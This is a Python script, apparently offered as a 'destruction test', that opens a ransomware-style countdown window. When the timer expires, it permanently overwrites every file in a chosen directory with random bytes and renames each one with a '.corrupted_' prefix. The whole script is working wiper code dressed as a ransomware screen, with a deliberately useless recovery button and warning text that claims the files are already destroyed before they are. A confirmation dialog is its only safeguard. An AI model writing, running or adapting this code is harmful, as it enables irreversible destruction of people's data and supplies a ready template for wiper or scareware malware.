import os
import time
import threading
import tkinter as tk
from tkinter import filedialog, messagebox

def corrupt_file(file_path):
    """Overwrite file with random garbage data to permanently destroy it."""
    try:
        file_size = os.path.getsize(file_path)
        corrupt_data = os.urandom(file_size)
        with open(file_path, "wb") as file:
            file.write(corrupt_data)
        # Rename to remove original extension
        base = os.path.basename(file_path)
        dir_name = os.path.dirname(file_path)
        new_name = os.path.join(dir_name, f".corrupted_{base}")
        os.rename(file_path, new_name)
        return True
    except Exception as e:
        print(f"Failed to corrupt {file_path}: {e}")
        return False

def corrupt_all_files(file_list):
    """Permanently corrupt all target files."""
    corrupted_count = 0
    for file_path in file_list:
        if os.path.isfile(file_path):
            if corrupt_file(file_path):
                corrupted_count += 1
    
    print(f"\n[!!!] TIMER EXPIRED - {corrupted_count} files have been permanently corrupted/destroyed.")
    print("[!!!] Data recovery is NOT possible.")

def recovery_mode(file_list, timer_seconds=30):
    """Fake recovery window - files are already destroyed when timer expires."""
    def fake_decryption():
        messagebox.showerror("FATAL ERROR", 
            "This is NOT ransomware. Files were permanently corrupted.\n"
            "Original data has been overwritten with random data.\n"
            "Recovery is impossible - this was a destruction test.")
        return False

    def update_timer(remaining):
        if remaining > 0:
            timer_label.config(text=f"Time remaining: {remaining} seconds")
            root.after(1000, update_timer, remaining - 1)
        else:
            timer_label.config(text="DESTRUCTION EXECUTED")
            root.after(500, lambda: corrupt_all_files(file_list))
            root.after(1000, root.destroy)

    root = tk.Tk()
    root.title("⚠ DESTRUCTION ACTIVE")
    root.geometry("450x220")

    label = tk.Label(root, text="Your files have been DESTROYED!", 
                     font=("Arial", 14, "bold"), fg="red")
    label.pack(pady=15)

    warning = tk.Label(
        root, 
        text=f"Files already overwritten with random data.\n"
             f"Remaining files will be corrupted in {timer_seconds}s.\n"
             f"No decryption key exists - this is permanent.",
        fg="darkred", font=("Arial", 10)
    )
    warning.pack(pady=10)

    timer_label = tk.Label(root, text="", font=("Arial", 12, "bold"))
    timer_label.pack(pady=5)

    decrypt_btn = tk.Button(
        root, text="Recover Files (Useless)", 
        command=fake_decryption, bg="lightcoral", state="disabled"
    )
    decrypt_btn.pack(pady=10)

    root.after(1000, update_timer, timer_seconds - 1)
    root.mainloop()

def destruction_attack():
    root = tk.Tk()
    root.withdraw()
    target_directory = filedialog.askdirectory(title="Select Target Directory for Destruction Test")

    if not target_directory:
        print("No directory selected. Exiting.")
        return

    target_files = []
    for filename in os.listdir(target_directory):
        file_path = os.path.join(target_directory, filename)
        if os.path.isfile(file_path):
            target_files.append(file_path)

    print(f"Queued {len(target_files)} files for destruction in: {target_directory}")
    print("WARNING: This will PERMANENTLY DESTROY the selected files.")
    print("Original data will be overwritten with random bytes - recovery is impossible.\n")
    
    # Ask for confirmation before proceeding
    confirm = messagebox.askyesno(
        "CONFIRM DESTRUCTION",
        f"Are you ABSOLUTELY SURE you want to permanently corrupt\n"
        f"{len(target_files)} files in:\n{target_directory}?\n\n"
        f"This CANNOT be undone!"
    )
    
    if not confirm:
        print("Destruction cancelled by user.")
        root.destroy()
        return

    # Launch recovery GUI with timer - note: files are corrupted on timer expiry
    recovery_mode(target_files, timer_seconds=30)

if __name__ == "__main__":
    destruction_attack()